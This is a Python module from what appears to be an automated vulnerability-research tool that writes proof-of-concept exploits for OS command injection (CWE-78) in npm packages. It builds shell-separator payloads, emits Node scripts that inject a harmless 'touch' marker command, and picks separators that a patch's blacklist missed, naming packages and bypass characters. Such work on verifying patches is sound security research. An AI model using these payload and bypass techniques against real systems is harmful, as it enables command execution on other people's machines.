"""CWE-78 — OS Command Injection strategy.

Triggered when a tainted string flows into ``child_process.exec`` (or a
package-specific wrapper) without escape. The strategy provides a skeleton
with a {{TRIGGER_CALL}} placeholder; the LLM concretizer fills it with a
call to the package's actual user-facing function, supplying a payload that
contains a shell separator (the Z3 model picks the separator) followed by
``touch /tmp/{MARKER_FILE}``. The oracle checks for the marker file's
existence in the sandbox.

How the patch is used: ``constraints`` looks for known sanitizer patterns in
the patch delta Δ and adds SMT clauses that encode "payload defeats the patch's
sanitizer", plus a comment header naming the pattern each clause came from. In
practice the base formula already implies the added clause (see
``_extract_cmd_guards``), so Δ adds provenance here rather than narrowing the
search.
"""
from __future__ import annotations

import re

from .base import PoVStrategy


_PWN_MARKER = "DELTAPOV_TRIGGERED"
# File whose presence in /tmp confirms the injected command ran. Using a
# planted file (vs. checking stdout) lets us catch cases where the package
# swallows command output but still spawns the shell.
MARKER_FILE = "/tmp/deltapov_pwn"


# Δ pattern recognisers. Each captures one common shape of sanitizer
# installed by a CWE-78 patch; the names line up with the "detected"
# strings emitted into the SMT comment header so both can be searched.
_PARSE_INT_RE = re.compile(r"\b(?:parseInt|Number)\s*\(")
_REGEX_TEST_RE = re.compile(r"\.test\s*\(|new\s+RegExp\s*\(")
_NAMED_VALIDATOR_RE = re.compile(r"isValid|sanitize|\bescape\s*\(|\bencodeURI")
_API_CHANGE_RE = re.compile(
    r"\b(?:spawn|execFile)\s*\(|require\s*\(\s*['\"]child_process['\"]"
)


def _extract_cmd_guards(sig) -> dict:
    """Detect sanitizer patterns in Δ and produce SMT clauses encoding
    "payload defeats this sanitizer". Mirrors ``PathTraversalStrategy``'s
    ``_extract_prefix_guards``: best-effort, returns ``{detected, clauses}``
    that the strategy's ``constraints`` method composes onto the base
    formula.

    Patterns recognised:
      - ``parseInt(...)`` / ``Number(...)`` coercion → adds a clause
        requiring the payload not be all-digits (entailed by the base
        disjunction, but adds explicit Δ provenance to the formula).
      - ``new RegExp(...)`` / ``.test(...)`` / ``isValid*`` / ``escape()``:
        marked detected-only. The base disjunction already requires a
        shell metachar — that's outside any plausible alphanumeric
        whitelist and inside any blacklist of shell separators — so the
        extra clause would be entailed. The marker is still useful for
        trace/provenance.
      - ``spawn(...)`` / ``execFile(...)`` / argv-array API switch: not a
        value-level sanitizer; the exploit window closes structurally.
        Marked detected-only; no clause to add.

    Δ awareness intentionally stays pattern-detection rather than full JS
    regex semantics: SMT-LIB2's regex dialect doesn't grok all JS regex
    features (e.g. capture groups, lookaround), so a faithful translation
    is future work.
    """
    delta_lines = [
        str(d) for d in (sig.delta or [])
        if not str(d).lstrip().startswith(("*", "//", "#"))
    ]
    delta_text = " ".join(delta_lines)

    detected: list[str] = []
    clauses: list[str] = []
    if _PARSE_INT_RE.search(delta_text):
        clauses.append(
            "; Δ guard: parseInt/Number coercion — require non-digit char\n"
            '(assert (not (str.in_re payload (re.* (re.range "0" "9")))))'
        )
        detected.append("numeric-coercion")
    if _NAMED_VALIDATOR_RE.search(delta_text) or _REGEX_TEST_RE.search(delta_text):
        detected.append("regex-validator")
    if _API_CHANGE_RE.search(delta_text):
        detected.append("api-change-to-argv")
    return {"detected": detected, "clauses": clauses}


# Shell metachars the PBT generator can try. Rule 3 covers sub-case (A)
# metachar-swap: bias toward the metachars the patch's blacklist did NOT block.
# Sub-case (B) specific-string stays Z3 (the
# transformational class), so this list is intentionally the metachar menu only.
# The set is the standard OS-command-injection separator/substitution vocabulary:
# command separators (`;`, `|`, `&`, newline) and inline-execution forms
# (backtick, `$(...)`).
# Source: PortSwigger, "OS command injection"
#   (https://portswigger.net/web-security/os-command-injection); OWASP, "Command
#   Injection" (https://owasp.org/www-community/attacks/Command_Injection).
_SHELL_METACHARS = [";", "|", "&", "`", "$(", "\n"]


def _cmd_payload(metachar: str, marker: str) -> str:
    """Build an injecting payload: separators chain a new command; the
    substitution forms must be closed (backtick pair, `$(...)`)."""
    if metachar == "`":
        return f"x`{marker}`"
    if metachar == "$(":
        return f"x$({marker})"
    return f"x{metachar}{marker}"  # ; | & newline


def _cmd_target_js(mod_expr: str, api) -> str:
    """JS expression resolving the command sink from a required module.

    Precedence: explicit ``api`` -> the module if it is itself callable -> the
    SOLE function export (deterministic call-shape discovery; ambiguous 0/>1
    left as the module: the case is reported as unreachable rather than guessed). Shared by loadCmdTarget (pbt_harness.js), build_probe_pov and
    build_replay_pov so all three invoke the same sink. Without it a module that
    exports its command function under a name (dns-sync -> resolve) is called as a
    bare object -> never reaches the sink -> a no_witness result that says nothing about the method.
    """
    import json as _json
    return ("(function(m,a){if(a)return m[a];"
            "if(typeof m==='function')return m;"
            "var f=Object.keys(m).filter(function(k){return typeof m[k]==='function';});"
            f"return f.length===1?m[f[0]]:m;}})({mod_expr},{_json.dumps(api)})")


_CHARCLASS_RE = re.compile(r"\[([^\]]+)\]")  # [;&|] char-class inside a blacklist regex


def _extract_blocked_metachars(sig) -> list[str]:
    """Best-effort: shell metachars the patch's blacklist regex rejects (from Δ).

    Drives the generator BIAS — we sample toward metachars NOT in this set
    (the swap bypass). Returns [] when no char-class blacklist is recoverable
    (then the generator tries the full menu).
    """
    blocked: list[str] = []
    for line in (sig.delta or []) + (sig.not_san or []):
        for cls in _CHARCLASS_RE.findall(str(line)):
            for m in _SHELL_METACHARS:
                if (m in cls) or (m == "$(" and "$" in cls):
                    blocked.append(m)
    return list(dict.fromkeys(blocked))


class CommandInjectionStrategy(PoVStrategy):
    cwe_id = "CWE-78"
    # Transformational (Π≠∅): bypassing a command-injection guard needs a
    # specific shell-metachar string, i.e. real value-level constraint solving.
    # The dispatcher keeps this on the Z3+LLM backend (pbt_primary stays False);
    # ``build_generator_spec`` below only covers sub-case A (metachar-swap) and
    # is reachable via an explicit backend="pbt" ablation, never by auto-route.
    pbt_primary = False

    candidate_sinks = ("exec", "execSync", "spawn", "spawnSync", "execFile")

    def build_generator_spec(self, sig, introspection: dict | None = None,
                             seed: int = 8821345) -> dict:
        """Compile the TaintSignature into a CmdInj PBT generator spec (sub-case A).

        Rule 3 realised for PBT: Σ -> the command-fragment input, Δ (the
        blacklist) -> ``metachar_domain`` bias (metachars NOT blocked = the
        swap bypass), ¬San -> "a marker command ran" property. Π ≠ ∅
        (transformational) is NOT modelled here — that is sub-case (B), kept
        for Z3. Pure + deterministic.
        """
        blocked = _extract_blocked_metachars(sig)
        candidates = [m for m in _SHELL_METACHARS if m not in blocked] or list(_SHELL_METACHARS)
        target = {"package": sig.package}
        if introspection:
            for k in ("api", "version", "shape"):
                if introspection.get(k):
                    target[k] = introspection[k]
        return {
            "cwe": self.cwe_id,
            "metachar_domain": candidates,       # bias toward UNBLOCKED metachars (swap)
            "blocked_metachars": blocked,
            "bias": {"metachar": 3, "random": 1},
            "sub_case": "A_metachar_swap",       # PBT scope; (B) specific-string -> Z3
            "detected_sanitizers": _extract_cmd_guards(sig)["detected"],
            "property_id": "command_injection_exec",
            "target": target,
            "seed": seed,
        }

    def build_replay_pov(self, spec: dict, witness: dict) -> str:
        """Deterministic standalone PoV from a CmdInj witness (no LLM).

        Calls the package's command sink with ``<metachar> touch MARKER`` and
        prints SUCCESS_MARKER iff the planted marker file appears (the injected
        command actually ran).
        """
        import json as _json
        target = spec.get("target", {}) or {}
        pkg = target.get("package", "PACKAGE")
        api = target.get("api")
        metachar = ((witness or {}).get("metachar")
                    or (witness or {}).get("value") or ";")
        payload = _cmd_payload(metachar, f"touch {MARKER_FILE}")
        target_expr = _cmd_target_js("mod", api)
        return f"""\
// Deterministic PoV (PBT backend) for {spec.get('cwe', self.cwe_id)} — command injection.
// Rendered from the shrunk witness metachar; no LLM. Run: node pov.js
const fs = require('fs');
const mod = require({_json.dumps(pkg)});
const target = {target_expr};
try {{ fs.unlinkSync({_json.dumps(MARKER_FILE)}); }} catch (e) {{}}
try {{ target({_json.dumps(payload)}); }} catch (e) {{}}
if (fs.existsSync({_json.dumps(MARKER_FILE)})) console.log("{_PWN_MARKER}");
else console.log("no_trigger");
"""

    PROBE_MARKER = "DELTAPOV_PROBE"

    def build_probe_pov(self, spec: dict, witness: dict) -> str:
        """Diagnostic PoV for the repair loop's FEEDBACK (not the oracle).

        Emits one JSON line ``DELTAPOV_PROBE{...}`` with:
          reached=true  -> the target function resolved and was called
          threw=<msg>   -> the call raised (wrong api / call-shape / reachability)
          marker=true   -> the injected marker file appeared (value-level trigger)
        Lets the loop tell a reachability miss (fix call-shape) from a value miss
        (fix metachar). The authoritative verdict still comes from build_replay_pov
        under drift_check; this probe never decides success. Unlinks the marker
        at start only; on trigger it leaves the marker behind — the caller /
        authoritative replay is responsible for its own pre-run unlink (it does).
        """
        import json as _json
        target = spec.get("target", {}) or {}
        pkg = target.get("package", "PACKAGE")
        api = target.get("api")
        metachar = ((witness or {}).get("metachar")
                    or (witness or {}).get("value") or ";")
        payload = _cmd_payload(metachar, f"touch {MARKER_FILE}")
        target_expr = _cmd_target_js("mod", api)
        return f"""\
// Reachability probe (feedback only) for {spec.get('cwe', self.cwe_id)}.
const fs = require('fs');
let reached = false, threw = null, marker = false;
try {{ fs.unlinkSync({_json.dumps(MARKER_FILE)}); }} catch (e) {{}}
try {{
  const mod = require({_json.dumps(pkg)});
  const target = {target_expr};
  reached = (typeof target === 'function');
  if (reached) target({_json.dumps(payload)});
}} catch (e) {{ threw = String(e && e.message || e); }}
marker = fs.existsSync({_json.dumps(MARKER_FILE)});
console.log("{self.PROBE_MARKER}" + JSON.stringify({{"reached": reached, "threw": threw, "marker": marker}}));
"""

    def constraints(self, sig):
        # Universal: payload contains a shell separator. CWE-78 invariant.
        # The working separator is package-specific (im-metadata bypasses with a
        # newline, diskusage-ng with $(...)), so the disjunction must list the
        # full menu — including newline (SMT-LIB escape \u{0a}) and backtick —
        # not just pipe. Otherwise Z3's witness can never name the real bypass
        # and success hinges on the LLM stumbling onto it at high temperature.
        clauses = [
            "(declare-const payload String)",
            "; shell separators (newline = \\u{0a}; backtick; ; && || $( | )",
            "(assert (or "
            '(str.contains payload "; ") '
            '(str.contains payload "&&") '
            '(str.contains payload "||") '
            '(str.contains payload "$(") '
            '(str.contains payload "`") '
            '(str.contains payload "\\u{0a}") '
            '(str.contains payload "|")))',
        ]
        guards = _extract_cmd_guards(sig)
        if guards["detected"]:
            # Δ-aware composition: prepend a comment marker listing the
            # patch sanitizers we identified, to trace any
            # extra clause back to a specific Δ pattern.
            clauses.append(
                f"; Δ guards detected: {', '.join(guards['detected'])}"
            )
            clauses.extend(guards["clauses"])
        return "\n".join(clauses)

    def build_pov_template(self, sig, model: dict, introspection: dict | None = None) -> str:
        """Return a skeleton with a {{TRIGGER_CALL}} placeholder.

        ``introspection`` is accepted for signature compatibility with the
        base class; CmdInj does not currently branch on shape.

        The LLM must invoke the package's actual command-running function with
        a payload of the form ``benign<sep>touch {MARKER_FILE}<sep>`` where
        the separator comes from the Z3 model (``model['payload']``).
        """
        pkg = sig.package or "PACKAGE"
        return f"""\
// Auto-generated PoV skeleton for {sig.cve_id or 'unknown CVE'} ({self.cwe_id})
// Package: {pkg}
const fs = require('fs');
const target = require('{pkg}');

// {{{{TRIGGER_CALL}}}}: invoke the package's actual command-running function
// with a payload that injects `touch {MARKER_FILE}` after a shell separator.
//
// The Z3 model proposes ONE separator, but the working one is PACKAGE-SPECIFIC
// — many packages strip or block the obvious `|`/`;` yet pass others. Try this
// menu (most reliable first) until the marker file appears; do NOT rely only on
// the Z3-suggested separator:
//   newline   "\\n touch {MARKER_FILE}"            // e.g. im-metadata
//   cmd-subst "$(touch {MARKER_FILE})"             // e.g. diskusage-ng
//   pipe      "| touch {MARKER_FILE}"
//   semicolon "; touch {MARKER_FILE}"
//   and/or    "&& touch {MARKER_FILE}"  "|| touch {MARKER_FILE}"
//   backtick  "`touch {MARKER_FILE}`"
// If the patch added a regex blacklist, avoid the separators it lists and pick
// one it missed (newline is commonly missed).
{{{{TRIGGER_CALL}}}}

if (fs.existsSync('{MARKER_FILE}')) {{
    console.log("{_PWN_MARKER}");
}} else {{
    console.log("no_trigger");
}}
"""

    def oracle(self, sandbox_output: str) -> bool:
        return _PWN_MARKER in sandbox_output
